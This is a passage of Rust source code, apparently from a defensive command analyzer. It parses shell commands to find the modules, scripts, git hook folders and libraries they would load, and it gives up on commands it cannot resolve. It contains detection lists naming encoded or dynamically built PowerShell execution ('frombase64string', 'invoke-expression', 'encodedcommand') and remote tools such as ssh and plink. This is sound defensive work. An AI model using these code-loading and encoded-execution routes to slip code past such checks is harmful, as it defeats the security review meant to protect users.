    "--env-file-if-exists",
    "--experimental-config-file",
    "--experimental-policy",
    "--import-map",
    "--config",
    "--test-reporter",
    "--test-global-setup",
    "--openssl-config",
    "--snapshot-blob",
];

const MAX_MODULE_PARTS: usize = 16;

const MAX_COMMAND_VALUES: usize = 64;

#[derive(Clone, Copy, PartialEq, Eq)]
enum Loader {
    Python,
    PythonRunner,
    PythonModule,
    Ruby,
    Perl,
    Lua,
    Node,
    Git,
    GitCommand,
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum Loaded {
    Skipped,
    Module,
    AppModule,
    ConfigModule,
    Plugin,
    LuaModule,
    RubyFile,
    NodeFile,
    Folder,
    GitSetting,
    GitDir,
    WorkTree,
    GitPrograms,
}

#[derive(Default)]
struct LoadedCode {
    places: std::collections::BTreeSet<String>,
    commands: Vec<(String, String)>,
    git_folders: std::collections::BTreeSet<(String, bool)>,
    moved: bool,
    unread: Option<&'static str>,
}

fn python_with_a_version(base: &str) -> bool {
    base.strip_prefix("python").is_some_and(|rest| {
        rest.starts_with(|c: char| c.is_ascii_digit() || c == '_')
            && rest
                .trim_end_matches(|c: char| c.is_ascii_alphabetic() || c == '_')
                .bytes()
                .all(|b| b.is_ascii_digit() || b == b'.')
    })
}

fn loader_named(base: &str) -> Option<Loader> {
    Some(match base {
        _ if python_with_a_version(base) => Loader::Python,
        _ if PYTHON_SERVERS.contains(&base) => Loader::PythonModule,
        "perl" => Loader::Perl,
        "lua" | "luajit" => Loader::Lua,
        "git" => Loader::Git,
        _ if PYTHON_NAMES.contains(&base) => Loader::Python,
        _ if PYTHON_RUNNERS.contains(&base) => Loader::PythonRunner,
        _ if RUBY_NAMES.contains(&base) => Loader::Ruby,
        _ if NODE_NAMES.contains(&base) => Loader::Node,
        _ => return None,
    })
}

fn command_variable(word: &str) -> Option<(&str, &str)> {
    word.split_once('=').filter(|(name, _)| {
        COMMAND_VARIABLES.contains(&name.trim_start_matches('!').to_ascii_lowercase().as_str())
    })
}

fn cannot_name_a_file(text: &str) -> bool {
    text.contains(['`', '*', '?', '[', '{', '%'])
        || text.contains("$(")
        || has_unknown_variable(text)
}

fn module_name(raw: &str) -> bool {
    !names_the_top(raw)
        && raw
            .chars()
            .all(|c| c.is_alphanumeric() || matches!(c, '_' | '.'))
}

impl LoadedCode {
    fn cannot_read(&mut self, why: &'static str) {
        self.unread.get_or_insert(why);
    }

    fn place(&mut self, place: String) {
        if self.places.len() >= MAX_SETTING_PLACES {
            self.cannot_read(UNREADABLE_LOADED_AMOUNT);
        } else {
            self.places.insert(home_spelling(&place).unwrap_or(place));
        }
    }

    fn python_module(&mut self, module: &str) {
        let parts: Vec<&str> = module.split('.').collect();
        if parts.len() > MAX_MODULE_PARTS {
            self.cannot_read(UNREADABLE_LOADED_AMOUNT);
            return;
        }
        for end in 1..=parts.len() {
            let folder = parts[..end].join("/");
            for ending in PYTHON_ENDINGS.iter().chain([&TAGGED_PYTHON_ENDING]) {
                self.place(format!("{folder}{ending}"));
                self.place(format!("{folder}/__init__{ending}"));
                if end == parts.len() {
                    self.place(format!("{folder}/__main__{ending}"));
                }
            }
            self.place(format!("{folder}/__pycache__"));
        }
        self.place("__pycache__".to_owned());
    }

    fn app_module(&mut self, raw: &str) {
        let named = raw.strip_prefix("python:").unwrap_or(raw);
        let drive = named.as_bytes().get(1) == Some(&b':');
        let app_at = named.char_indices().skip(if drive { 2 } else { 0 });
        let end = app_at
            .filter(|(_, c)| *c == ':')
            .map(|(at, _)| at)
            .next()
            .unwrap_or(named.len());
        let module = &named[..end];
        if module.contains(['/', '\\']) {
            for ending in PYTHON_ENDINGS.iter().chain([&"", &TAGGED_PYTHON_ENDING]) {
                self.place(format!("{module}{ending}"));
            }
        } else if !(module.is_empty() || module.starts_with('-'))
            && module_name(&module.replace('-', "_"))
        {
            self.python_module(module);
        }
    }

    fn git_setting(&mut self, text: &str) {
        let name = name_of(text);
        if name.contains(['$', '`', '(', '{', '*', '?', '[', '%']) {
            self.cannot_read(UNREADABLE_GIT_SETTINGS);
            return;
        }
        let folder = text.split_once('=').map_or("", |(_, value)| value);
        let runs_programs_in = GIT_PROGRAM_FOLDER_SETTINGS
            .iter()
            .any(|known| known.eq_ignore_ascii_case(name));
        if runs_programs_in && !folder.is_empty() {
            self.load(Loaded::GitPrograms, folder, folder);
        }
    }

    fn load(&mut self, kind: Loaded, text: &str, raw: &str) {
        if kind == Loaded::Skipped || raw.is_empty() {
            return;
        }
        if kind == Loaded::GitSetting {
            self.git_setting(text);
            return;
        }
        if (kind == Loaded::Plugin && raw.starts_with("no:"))
            || (kind == Loaded::ConfigModule && cannot_name_a_file(text))
        {
            return;
        }
        if cannot_name_a_file(text) {
            self.cannot_read(UNREADABLE_LOADED_CODE);
            return;
        }
        match kind {
            Loaded::Module if raw == "timeit" => self.cannot_read(UNREADABLE_INLINE_CODE),
            Loaded::Module if module_name(&raw.replace('-', "_")) => self.python_module(raw),
            Loaded::Module => self.cannot_read(UNREADABLE_LOADED_CODE),
            Loaded::AppModule | Loaded::ConfigModule => self.app_module(raw),
            Loaded::Plugin => {
                if module_name(raw) {
                    self.python_module(raw);
                }
            }
            Loaded::LuaModule => {
                let module = raw.rsplit('=').next().unwrap_or_default();
                let whole = module.replace('.', "/");
                let first = module.split('.').next().unwrap_or_default();
                for ending in LUA_ENDINGS {
                    self.place(format!("{whole}{ending}"));
                    self.place(format!("{first}{ending}"));
                }
            }
            Loaded::RubyFile => {
                for ending in RUBY_ENDINGS {
                    self.place(format!("{raw}{ending}"));
                }
            }
            Loaded::NodeFile => self.node_file(raw),
            Loaded::Folder => {
                for folder in raw.split([';', ':']).chain([raw]) {
                    if !folder.is_empty() {
                        self.place(folder.to_owned());
                    }
                }
            }
            Loaded::GitDir | Loaded::WorkTree | Loaded::GitPrograms => self.git_folder(raw, kind),
            Loaded::Skipped | Loaded::GitSetting => {}
        }
    }

    fn node_file(&mut self, raw: &str) {
        if raw.starts_with("node:") {
            return;
        }
        if raw.contains("://")
            || ["file:", "data:", "#"]
                .iter()
                .any(|start| raw.starts_with(start))
        {
            self.cannot_read(UNREADABLE_LOADED_CODE);
            return;
        }
        for ending in NODE_ENDINGS {
            self.place(format!("{raw}{ending}"));
        }
        if !(starts_absolute(raw) || raw.starts_with(['.', '$'])) {
            let package = raw.split('/').next().unwrap_or_default();
            self.place(format!("node_modules/{package}"));
        }
    }

    fn git_folder(&mut self, raw: &str, kind: Loaded) {
        let folder = raw.trim_end_matches(['/', '\\']).trim_start_matches("./");
        let own = match kind {
            Loaded::WorkTree => matches!(folder, "" | "."),
            Loaded::GitDir => folder == ".git" || git_dir_rest(folder) == Some(""),
            _ => false,
        };
        if own {
            return;
        }
        if git_dir_rest(folder).is_some() || (folder.is_empty() && !starts_absolute(raw)) {
            self.cannot_read(UNREADABLE_GIT_SETTINGS);
            return;
        }
        let folder = home_spelling(folder).unwrap_or_else(|| folder.to_owned());
        self.git_folders.insert((folder, kind == Loaded::GitDir));
        if self.git_folders.len() > MAX_COMMAND_VALUES {
            self.cannot_read(UNREADABLE_LOADED_AMOUNT);
        }
    }

    fn notice_moves(&mut self, word: &str, next: Option<&CommandWord>) {
        let stays = next.is_some_and(|next| matches!(next.raw.as_str(), "" | "."));
        let short = word.starts_with('-') && !word.starts_with("--") && word.contains('C');
        self.moved |= (short && !(word.ends_with('C') && stays))
            || word.starts_with("--ch")
            || FOLDER_CHANGERS.contains(&base_program(word).as_str())
            || glued_folder_change(word).is_some();
    }
}

#[derive(PartialEq, Eq)]
struct LoadReader {
    loader: Loader,
    expects: Option<Loaded>,
}

impl LoadReader {
    fn short_options(
        &mut self,
        flags: (&str, &str),
        kinds: &[(char, Loaded)],
        ends: &[char],
        found: &mut LoadedCode,
    ) {
        let (text, raw) = flags;
        for (at, letter) in text.char_indices() {
            if ends.contains(&letter) {
                return;
            }
            let Some((_, kind)) = kinds.iter().find(|(known, _)| *known == letter) else {
                continue;
            };
            let from = at + letter.len_utf8();
            let glued = &text[from..];
            if glued.is_empty() {
                self.expects = Some(*kind);
            } else {
                found.load(*kind, glued, raw.get(from..).unwrap_or(glued));
            }
            if *kind == Loaded::Module {
                self.loader = Loader::PythonModule;
            }
            return;
        }
    }

    fn long_option(&mut self, word: &CommandWord, kind: Loaded, found: &mut LoadedCode) {
        match (word.text.split_once('='), word.raw.split_once('=')) {
            (Some((_, text)), Some((_, raw))) => found.load(kind, text, raw),
            _ => self.expects = Some(kind),
        }
    }

    fn read(&mut self, word: &CommandWord, found: &mut LoadedCode) -> bool {
        let (text, raw) = (word.text.as_str(), word.raw.as_str());
        let expected = self.expects.take();
        if let Some(kind) = expected {
            found.load(kind, text, raw);
        }
        if raw.len() > 1 && raw.starts_with('-') {
            self.read_option(word, found);
            return true;
        }
        let may_be_positional =
            self.loader == Loader::PythonModule && expected == Some(Loaded::Folder);
        if expected.is_some() && !may_be_positional {
            return true;
        }
        match self.loader {
            Loader::PythonModule => {
                let module = raw.split(':').next().unwrap_or_default();
                if module_name(module) {
                    found.load(Loaded::Module, module, module);
                }
                true
            }
            Loader::PythonRunner | Loader::GitCommand => true,
            Loader::Node => matches!(raw, "run" | "test" | "inspect"),
            Loader::Git if matches!(raw, "init" | "init-db" | "clone") => {
                self.loader = Loader::GitCommand;
                true
            }
            _ => false,
        }
    }

    fn read_option(&mut self, word: &CommandWord, found: &mut LoadedCode) {
        let raw = word.raw.as_str();
        let long = raw.starts_with("--");
        let name = name_of(raw).replace('_', "-").to_ascii_lowercase();
        let flags = (word.text.get(1..).unwrap_or_default(), &raw[1..]);
        match self.loader {
            Loader::Python if long => {
                if raw == "--check-hash-based-pycs" {
                    self.expects = Some(Loaded::Skipped);
                }
            }
            Loader::Python => self.short_options(
                flags,
                &[
                    ('m', Loaded::Module),
                    ('W', Loaded::Skipped),
                    ('X', Loaded::Skipped),
                    ('Q', Loaded::Skipped),
                ],
                &['c', ':', 'V'],
                found,
            ),
            Loader::PythonRunner | Loader::PythonModule if long => {
                let kind = python_option(&name).filter(|kind| {
                    self.loader == Loader::PythonModule || *kind == Loaded::AppModule
                });
                if let Some(kind) = kind {
                    self.long_option(word, kind, found);
                }
            }
            Loader::PythonRunner | Loader::PythonModule => {
                if self.loader == Loader::PythonModule
                    && let Some(kind) = python_letter(flags.1)
                {
                    if raw.len() == 2 {
                        self.expects = Some(kind);
                    } else {
                        let glued = flags.0.get(1..).unwrap_or_default();
                        found.load(kind, glued, raw.get(2..).unwrap_or_default());
                    }
                } else if raw.starts_with("-m") || raw.starts_with("-p") {
                    self.loader = Loader::PythonModule;
                    if raw.len() == 2 {
                        self.expects = Some(Loaded::Plugin);
                    } else {
                        found.load(
                            Loaded::Plugin,
                            flags.0.get(1..).unwrap_or_default(),
                            &raw[2..],
                        );
                    }
                }
            }
            Loader::Ruby if long => match name.as_str() {
                "--require" | "--rakefile" | "--helpers" => {
                    self.long_option(word, Loaded::RubyFile, found);
                }
                "--libdir" | "--include" => self.long_option(word, Loaded::Folder, found),
                _ => {}
            },
            Loader::Ruby => {
                if flags.1.starts_with('f') && flags.1.len() > 1 {
                    found.load(
                        Loaded::RubyFile,
                        flags.0.get(1..).unwrap_or_default(),
                        &flags.1[1..],
                    );
                }
                self.short_options(
                    flags,
                    &[
                        ('r', Loaded::RubyFile),
                        ('I', Loaded::Folder),
                        ('R', Loaded::Folder),
                    ],
                    &['C', 'E', 'F', 'x', 'i', 'e', ':'],
                    found,
                );
            }
            Loader::Perl => self.short_options(
                flags,
                &[('I', Loaded::Folder)],
                &['e', 'E', 'M', 'm', 'F', 'i', 'x', 'C', 'D', 'V', ':'],
                found,
            ),
            Loader::Lua => self.short_options(
                flags,
                &[('l', Loaded::LuaModule), ('j', Loaded::LuaModule)],
                &['e', 'O', 'b', '-'],
                found,
            ),
            Loader::Node if long => {
                if NODE_FILE_OPTIONS.contains(&name.as_str()) {
                    self.long_option(word, Loaded::NodeFile, found);
                }
            }
            Loader::Node => self.short_options(
                flags,
                &[
                    ('r', Loaded::NodeFile),
                    ('c', Loaded::NodeFile),
                    ('C', Loaded::Skipped),
                ],
                &['e', 'p'],
                found,
            ),
            Loader::GitCommand if long => {
                if name.starts_with("--te") {
                    self.long_option(word, Loaded::GitPrograms, found);
                } else if name.starts_with("--conf") {
                    self.long_option(word, Loaded::GitSetting, found);
                }
            }
            Loader::GitCommand => self.short_options(
                flags,
                &[('c', Loaded::GitSetting)],
                &['o', 'b', 'u', 'j'],
                found,
            ),
            Loader::Git => match name.as_str() {
                "--git-dir" => self.long_option(word, Loaded::GitDir, found),
                "--work-tree" => self.long_option(word, Loaded::WorkTree, found),
                "--exec-path" if raw.contains('=') => {
                    self.long_option(word, Loaded::GitPrograms, found);
                }
                _ if raw == "-c" => self.expects = Some(Loaded::GitSetting),
                _ if GIT_OPTIONS_WITH_VALUE.contains(&raw) => {
                    self.expects = Some(Loaded::Skipped);
                }
                _ => {}
            },
        }
    }
}

fn text_inside(raw: &str) -> String {
    if has_substitution(raw) {
        return raw.replace("$(", " ; ").replace([')', '`'], " ; ");
    }
    match raw.split_once('=') {
        Some((name, value)) if !splits_again(name) => value.to_owned(),
        _ => raw.to_owned(),
    }
}

fn redirects(word: Option<&CommandWord>) -> bool {
    word.is_some_and(|word| word.separator && word.text.starts_with(['<', '>']))
}

#[derive(Default)]
struct LoadReaders {
    active: Vec<LoadReader>,
    paused: Option<Vec<LoadReader>>,
    skips_target: bool,
}

impl LoadReaders {
    fn read_separator(&mut self, words: &[CommandWord], at: usize, found: &mut LoadedCode) {
        let next = words.get(at + 1);
        let after_redirect = at > 0 && redirects(words.get(at - 1));
        match words[at].text.as_str() {
            sign if sign.starts_with(['<', '>']) => self.skips_target = true,
            "&" | "|" if after_redirect => {}
            "&" if redirects(next) => {}
            "(" if after_redirect => {
                self.skips_target = false;
                self.paused.get_or_insert(std::mem::take(&mut self.active));
            }
            ")" if self.paused.is_some() => self.active = self.paused.take().unwrap_or_default(),
            "{" if next.is_some_and(|next| next.separator && next.text.starts_with('}')) => {}
            "}" if at > 0 && words[at - 1].separator && words[at - 1].text == "{" => {}
            sign => {
                if sign.starts_with('{') && !self.active.is_empty() {
                    found.cannot_read(UNREADABLE_LOADED_CODE);
                }
                self.skips_target = false;
                self.active.clear();
            }
        }
    }

    fn read_word(&mut self, words: &[CommandWord], at: usize, found: &mut LoadedCode) {
        let word = &words[at];
        let descriptor =
            redirects(words.get(at + 1)) && word.raw.bytes().all(|b| b.is_ascii_digit());
        if std::mem::take(&mut self.skips_target) || descriptor {
            return;
        }
        let mut still_active: Vec<LoadReader> = Vec::new();
        for mut reader in std::mem::take(&mut self.active) {
            if reader.read(word, found) && !still_active.contains(&reader) {
                still_active.push(reader);
            }
        }
        self.active = still_active;
        if word.raw.starts_with('-') {
            return;
        }
        let base = base_program(word.raw.trim_start_matches(['!', '@', '(', '$', '`']));
        let named =
            loader_named(&base).or_else(|| word.windows_base().as_deref().and_then(loader_named));
        if let Some(loader) = named {
            let reader = LoadReader {
                loader,
                expects: None,
            };
            if !self.active.contains(&reader) {
                self.active.push(reader);
            }
        }
    }
}

type WordsRead = std::collections::HashMap<String, std::rc::Rc<[CommandWord]>>;

fn words_once(text: &str, read: &mut WordsRead) -> std::rc::Rc<[CommandWord]> {
    if let Some(words) = read.get(text) {
        return words.clone();
    }
    let words: std::rc::Rc<[CommandWord]> = command_words(&working_folder_as_top(text)).into();
    read.insert(text.to_owned(), words.clone());
    words
}

fn read_loaded_code(text: &str, depth: usize, found: &mut LoadedCode, read: &mut WordsRead) {
    if depth > MAX_NESTED_SETTINGS {
        if may_load_code(text) {
            found.cannot_read(UNREADABLE_LOADED_AMOUNT);
        }
        return;
    }
    let words = words_once(text, read);
    let mut readers = LoadReaders::default();
    let mut after_set = false;
    for (at, word) in words.iter().enumerate() {
        if found.unread.is_some() {
            return;
        }
        if word.separator {
            readers.read_separator(&words, at, found);
            after_set = false;
            continue;
        }
        readers.read_word(&words, at, found);
        found.notice_moves(&word.raw, words.get(at + 1));
        if let Some((name, value)) = command_variable(&word.raw) {
            if found.commands.len() >= MAX_COMMAND_VALUES {
                found.cannot_read(UNREADABLE_LOADED_AMOUNT);
                return;
            }
            let mut value = value.to_owned();
            if after_set {
                for next in words[at + 1..].iter().take_while(|next| !next.separator) {
                    value.push(' ');
                    value.push_str(&next.raw);
                }
            }
            found.commands.push((name.to_ascii_lowercase(), value));
        } else if word.raw.contains(char::is_whitespace) {
            let inside = text_inside(&word.raw);
            if inside != text {
                read_loaded_code(&inside, depth + 1, found, read);
            }
        }
        after_set = word.raw.eq_ignore_ascii_case("set");
    }
}

const PROGRAM_FILE_ENDINGS: &[&str] = &[
    ".exe", ".com", ".bat", ".cmd", ".ps1", ".vbs", ".vbe", ".js", ".jse", ".wsf", ".wsh", ".msc",
];

const SCRIPT_FILE_ENDINGS: &[&str] = &[
    ".sh", ".bash", ".zsh", ".fish", ".py", ".pyw", ".pl", ".rb", ".php", ".lua", ".jar", ".exe",
    ".cmd", ".bat", ".ps1", ".cs",
];

const POWERSHELL_FILE_ENDINGS: &[&str] = &[".ps1", ".psm1", ".psd1", ".cdxml", ".dll"];

const LIBRARY_FILE_ENDINGS: &[&str] = &[".dll"];

const NODE_SCRIPT_ENDINGS: &[&str] = &[
    ".js", ".cjs", ".mjs", ".json", ".node", ".ts", ".cts", ".mts", ".jsx", ".tsx",
];

const POWERSHELL_FILE_OPENERS: &[&str] = &[
    "source",
    "import-module",
    "ipmo",
    "start-job",
    "sajb",
    "start-threadjob",
    "invoke-command",
    "icm",
];

const PROGRAM_OPENERS: &[&str] = &[
    "start-process",
    "saps",
    "invoke-item",
    "ii",
    "cmd",
    "explorer",
    "conhost",
];

const LIBRARY_OPENERS: &[&str] = &["rundll", "regsvr"];

fn runs_like_node(base: &str) -> bool {
    NODE_NAMES.contains(&base) || SCRIPT_RUNNERS.contains(&base)
}

fn endings_tried_by(runner: &str) -> &'static [&'static str] {
    if runs_like_node(runner) {
        NODE_SCRIPT_ENDINGS
    } else if POWERSHELL_NAMES.contains(&runner) || POWERSHELL_FILE_OPENERS.contains(&runner) {
        POWERSHELL_FILE_ENDINGS
    } else if LIBRARY_OPENERS.contains(&runner) || runner == ADD_TYPE {
        LIBRARY_FILE_ENDINGS
    } else if PROGRAM_WRAPPERS.contains(&runner) || PROGRAM_OPENERS.contains(&runner) {
        PROGRAM_FILE_ENDINGS
    } else {
        &[]
    }
}

fn names_beside(path: &str, endings: &[&str]) -> Vec<String> {
    let name = path.rsplit(['/', '\\']).next().unwrap_or_default();
    let lower = name.to_ascii_lowercase();
    let ends_as_tried = endings.iter().any(|ending| lower.ends_with(ending));
    let ends_as_written = SCRIPT_FILE_ENDINGS
        .iter()
        .any(|ending| lower.ends_with(ending));
    if name.is_empty()
        || names_the_top(name)
        || ends_as_tried
        || ends_as_written
        || path.contains("://")
    {
        return Vec::new();
    }
    endings
        .iter()
        .map(|ending| format!("{path}{ending}"))
        .collect()
}

fn read_run_word(runner: &str, word: &CommandWord, found: &mut LoadedCode) {
    let lead = word.raw.trim_start_matches(['!', '@']);
    let endings = endings_tried_by(runner);
    if endings.is_empty()
        || is_assignment(lead)
        || cannot_name_a_file(word.text.trim_start_matches(['!', '@']))
    {
        return;
    }
    let named = if lead.starts_with('-') {
        option_glued_value(lead)
    } else {
        Some(lead)
    };
    for path in named.unwrap_or_default().split(',') {
        let library = LIBRARY_OPENERS.contains(&runner);
        let switch = path.starts_with('/') && !path[1..].contains(['/', '\\']);
        if switch || !(path.contains(['/', '\\']) || library) {
            continue;
        }
        for place in names_beside(path, endings) {
            found.place(place);
        }
        if library {
            return;
        }
    }
}

fn read_run_files(text: &str, depth: usize, found: &mut LoadedCode, read: &mut WordsRead) {
    if depth > MAX_NESTED_SETTINGS || !holds_any(text, &['/', '\\', ',']) {
        return;
    }
    let mut watch = ScriptWatch::Program;
    let mut library_next = false;
    let mut library_list = false;
    let mut adds_types = false;
    let mut after_option = false;
    let mut runs_after_x = false;
    let mut after_x = false;
    let words = words_once(text, read);
    for (at, word) in words.iter().enumerate() {
        if found.unread.is_some() {
            return;
        }
        if redirect_part(&words, at) {
            continue;
        }
        if word.separator {
            watch = ScriptWatch::Program;
            adds_types = false;
            after_option = false;
            runs_after_x = false;
            after_x = false;
            continue;
        }
        if redirect_target(&words, at) || stream_before_redirect(&words, at) {
            continue;
        }
        if word.raw.contains(char::is_whitespace) {
            let inside = text_inside(&word.raw);
            if inside != text {
                read_run_files(&inside, depth + 1, found, read);
            }
        }
        let lead = after_leading(&word.raw, b"!@");
        let base = base_program(lead);
        adds_types |= base == ADD_TYPE
            || (lead.starts_with('$')
                && lead
                    .rsplit_once('=')
                    .is_some_and(|(_, value)| value.eq_ignore_ascii_case(ADD_TYPE)));
        let assembly = adds_types && names_an_assembly(lead);
        let listed = library_list && lead.starts_with(',');
        let library = std::mem::replace(&mut library_next, assembly) || listed;
        if library || assembly {
            read_run_word(ADD_TYPE, word, found);
            library_next |= lead.ends_with(',');
        }
        library_list = library || assembly;
        if let Some((name, value)) = lead.split_once('=')
            && COMMAND_OPTIONS.contains(&name)
        {
            read_run_files(value, depth + 1, found, read);
        }
        let code = after_option && word.raw.contains(char::is_whitespace);
        after_option = matches!(lead.as_bytes().first(), Some(b'-' | b'/'));
        runs_after_x |= SUBCOMMANDS_RUNNING_AFTER_X.contains(&lead);
        match &watch {
            _ if code => {}
            _ if std::mem::replace(&mut after_x, runs_after_x && lead == "-x") => {
                read_run_word(PROGRAM_OPENERS[0], word, found);
            }
            ScriptWatch::Program | ScriptWatch::Code => {
                read_run_word(PROGRAM_OPENERS[0], word, found);
            }
            ScriptWatch::Script { runner, .. } => {
                read_run_word(runner, word, found);
                if runner == "cmd"
                    && let Some(glued) = cmd_glued_script(lead)
                {
                    read_run_files(glued, depth + 1, found, read);
                }
            }
            _ => {}
        }
        let set_first = matches!(watch, ScriptWatch::Program) && is_assignment(lead);
        if set_first {
            continue;
        }
        watch = if runs_like_node(&base) && !lead.starts_with('-') {
            ScriptWatch::Script {
                runner: base,
                value_next: false,
                skipped: 0,
            }
        } else {
            word_before_a_script(watch, lead, &base)
        };
    }
}

const LOADED_CODE_SIGNS: &[&str] = &[
    "py", "coverage", "uv", "pdb", "ruby", "irb", "rake", "rspec", "erb", "perl", "lua", "node",
    "bun", "deno", "tsx", "ts-node", "mocha", "git",
];

const GIT_LOADING_SIGNS: &[&str] = &[
    "include",
    "exec-path",
    "git-dir",
    "work-tree",
    "config-env",
    "hookspath",
    "template",
];

fn may_load_code(text: &str) -> bool {
    let lower = without_quoting(text);
    lower.contains(['$', '%', '{', '*', '?', '['])
        || text.contains('`')
        || LOADED_CODE_SIGNS
            .iter()
            .filter(|sign| **sign != "git")
            .chain(PYTHON_SERVERS)
            .chain(GIT_LOADING_SIGNS)
            .any(|sign| lower.contains(sign))
        || COMMAND_VARIABLES.iter().any(|name| {
            lower
                .match_indices(name)
                .any(|(at, name)| assigns_after(&lower[at + name.len()..]))
        })
}

fn loaded_code(text: &str) -> LoadedCode {
    let mut found = LoadedCode::default();
    let mut read = WordsRead::new();
    let lower = without_quoting(text);
    if LOADED_CODE_SIGNS
        .iter()
        .chain(PYTHON_SERVERS)
        .chain(COMMAND_VARIABLES)
        .any(|sign| lower.contains(sign))
    {
        read_loaded_code(text, 0, &mut found, &mut read);
    }
    read_run_files(text, 0, &mut found, &mut read);
    found
}

impl GitCode {
    fn add_loaded_code(&mut self, words: &WordsOf, texts: &[String], nested: bool) {
        let mut places = std::collections::HashSet::new();
        let mut commands = std::collections::BTreeSet::new();
        for text in texts {
            let mut found = loaded_code(text);
            if text.contains('\\') {
                found
                    .places
                    .extend(loaded_code(&text.replace('\\', "/")).places);
            }
            if let Some(why) = found.unread {
                self.cannot_read(words.what, why);
            }
            for place in found.places {
                if places.len() > MAX_SETTING_PLACES {
                    self.cannot_read(words.what, UNREADABLE_LOADED_AMOUNT);
                    break;
                }
                if places.insert(place.clone()) {
                    self.add_places(words.top, &place, words.what);
                }
            }
            for (folder, holds_settings) in found.git_folders {
                let steps_out = folder.split(['/', '\\']).any(|part| part == "..");
                if steps_out || (found.moved && !starts_absolute(&folder)) {
                    self.cannot_read(words.what, UNREADABLE_GIT_SETTINGS);
                }
                self.read_git_folder(words, &folder, holds_settings);
            }
            commands.extend(found.commands);
        }
        if commands.is_empty() {
            return;
        }
        if !nested
            || commands.len() > MAX_COMMAND_VALUES
            || words.setting.depth >= MAX_NESTED_SETTINGS
        {
            self.cannot_read(words.what, UNREADABLE_LOADED_AMOUNT);
            return;
        }
        for (name, value) in commands {
            let command = SettingValue {
                name: format!("{} ({name})", words.setting.name),
                value: &value,
                no_shell: false,
                command: words.setting.command,
                used: words.setting.used,
                depth: words.setting.depth + 1,
            };
            self.read_value(&command, words.top, words.root_key, words.aliases);
        }
    }

    fn read_git_folder(&mut self, words: &WordsOf, folder: &str, holds_settings: bool) {
        for place in expanded_places(words.top, folder, false) {
            let place = self.disk.real_path(&place);
            if within(words.root_key, &path_key(&place))
                && holds_settings
                && place.join("config").exists()
            {
                self.cannot_read(words.what, UNREADABLE_GIT_SETTINGS);
            }
            self.places.push((place, words.what.to_owned()));
        }
    }
}

fn unread_tilde(word: &str) -> bool {
    std::iter::once(0)
        .chain(word.match_indices(['=', ':']).map(|(at, _)| at + 1))
        .filter(|&at| word[at..].starts_with('~'))
        .any(|at| {
            let prefix = word[at + 1..]
                .split(['/', '\\', ':'])
                .next()
                .unwrap_or_default();
            !(prefix.is_empty() || prefix == "+")
        })
}

fn unread_program_name(lead: &str, base: &str) -> bool {
    let short_name = lead
        .as_bytes()
        .windows(2)
        .any(|pair| pair[0] == b'~' && pair[1].is_ascii_digit());
    let powershell_like = (base.starts_with("pwsh") || base.starts_with("powershell"))
        && !POWERSHELL_NAMES.contains(&base);
    short_name || powershell_like
}

fn outside_substitutions(word: &str) -> String {
    let mut out = String::with_capacity(word.len());
    let mut chars = word.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '`' {
            for next in chars.by_ref() {
                if next == '`' {
                    break;
                }
            }
        } else if c == '$' && chars.peek() == Some(&'(') {
            let mut depth = 0usize;
            for next in chars.by_ref() {
                if next == '(' {
                    depth += 1;
                } else if next == ')' {
                    depth = depth.saturating_sub(1);
                    if depth == 0 {
                        break;
                    }
                }
            }
        } else {
            out.push(c);
        }
    }
    out
}

fn has_extension(word: &str) -> bool {
    word.rfind('.').is_some_and(|dot| {
        dot + 1 < word.len()
            && !word[..dot].ends_with('.')
            && word[dot + 1..].chars().all(|c| c.is_ascii_alphanumeric())
    })
}

fn has_closed_substitution(word: &str) -> bool {
    word.contains("$(") || word.matches('`').nth(1).is_some()
}

fn path_with_substitution(word: &str) -> bool {
    has_closed_substitution(word) && {
        let rest = outside_substitutions(word);
        rest.contains(['/', '\\']) || has_extension(&rest)
    }
}

const PROGRAM_WRAPPERS: &[&str] = &[
    "time",
    "command",
    "builtin",
    "exec",
    "nice",
    "nohup",
    "env",
    "sudo",
    "doas",
    "xargs",
    "setsid",
    "stdbuf",
    "timeout",
    "winpty",
    "start",
    "call",
    "noglob",
    "busybox",
    "chronic",
    "unbuffer",
    "ionice",
    "taskset",
    "flock",
    "watch",
    "strace",
    "ltrace",
    "mintty",
    "wsl",
    "runas",
    "chrt",
    "numactl",
    "firejail",
    "caffeinate",
    "nocorrect",
    "parallel",
    "script",
    "coproc",
    "rlwrap",
    "uvx",
];

const SLASH_OPTION_WRAPPERS: &[&str] = &["start", "call", "runas"];

const INLINE_CODE_PROGRAMS: &[&str] = &[
    "python",
    "pythonw",
    "py",
    "pyw",
    "pypy",
    "node",
    "nodejs",
    "bun",
    "ruby",
    "perl",
    "php",
    "deno",
    "awk",
    "gawk",
    "mawk",
    "nawk",
    "find",
    "script",
    "lua",
    "luajit",
    "julia",
    "rscript",
    "osascript",
    "groovy",
    "ipython",
    "ptipython",
    "r",
    "rterm",
    "jrunscript",
    "xonsh",
];

const ORDER_FREE_PROGRAMS: &[&str] = &["awk", "gawk", "mawk", "nawk", "find", "script"];

fn reading_signs_starting_with(first: u8) -> &'static [&'static str] {
    match first {
        b'a' => &["awk", ADD_TYPE],
        b'b' => &["bun"],
        b'c' => &["cd", "chdir", "cmd"],
        b'd' => &["deno"],
        b'e' => &["env"],
        b'f' => &["find", "forfiles"],
        b'g' => &["groovy"],
        b'i' => &["irb"],
        b'h' => &["hatch"],
        b'j' => &["julia", "jshell", "jupyter"],
        b'l' => &["lua"],
        b'n' => &["node"],
        b'p' => &[
            "py",
            "perl",
            "php",
            "pwsh",
            "pushd",
            "powershell",
            "plink",
            "pscp",
            "psftp",
            "parallel",
        ],
        b'r' => &["ruby", "rterm"],
        b's' => &["script", "sed", "ssh", "scp", "sftp"],
        b't' => &["tclsh", "tar"],
        b'u' => &["uv"],
        b'w' => &["wish"],
        b'x' => &["xargs", "xonsh"],
        _ => &[],
    }
}

fn names_a_reading_sign(lower: &str) -> bool {
    let bytes = lower.as_bytes();
    (0..bytes.len()).any(|at| {
        reading_signs_starting_with(bytes[at])
            .iter()
            .any(|sign| bytes[at..].starts_with(sign.as_bytes()))
    })
}

const BUILT_CODE_SIGNS: &[&str] = &[
    "frombase64string",
    "invoke-expression",
    "scriptblock]",
    "encodedcommand",
    "invokecommand",
    "newscriptblock",
    "invokescript",
    ".invoke(",
];

const ADD_TYPE: &str = "add-type";

const MAX_ADD_TYPES: usize = 16;

const MAX_TYPE_VARIABLES: usize = 16;

const ADD_TYPE_CODE: &[&str] = &["typedefinition", "memberdefinition"];

const ADD_TYPE_FILES: &[&str] = &["path", "literalpath", "pspath"];

